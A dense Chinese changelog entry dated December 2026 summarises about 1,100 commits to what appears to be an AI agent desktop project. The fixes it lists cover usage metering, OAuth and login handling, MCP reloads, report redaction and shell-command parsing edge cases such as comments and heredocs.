- 2026-12-16 基于 commit f40cda1702 补充：桌面 Quick Entry 按名附窗口与远程 HTML 预览放宽与导出菜单、硬退出 budget 容纳分离 SQLite 写、排队压缩按内容认摘要、自动剪枝批间一致性、MCP 借用视图重载对账与 OAuth 重发丢响应花费保持、用量仪表读数按生效登录归属与 usage 429 扣住全部刷新路径与用量凭据验证链、Anthropic 绑定登录并发裁定、video_generate 参考输入按 capabilities 铺开与 FAL 目录派发统一、引用报告清单按报告隔离与脱敏边界与 office 导出、适配器所有权记录随配置清理、failure_attempts 按路由记录与回合结束钩子原因类别、device 分块精确读与后台任务归属、写分类早期检查只跑有门提示的批次、行尾注释藏 ln 与续行注释词状态与 heredoc tab 缩进、桌面例行任务默认暂停保存、配置锁后重查与并发编辑保留、连接应用按 agent 各自关闭、压缩聊天只对无标记 worker 子代重开、遥测 Welcome 路由区分（1101 条提交，非 merge 1036，插件目录数据条目按既有口径不计，revert 2 条按终态计：dotenv receipts 识别、config section bot 开关）。
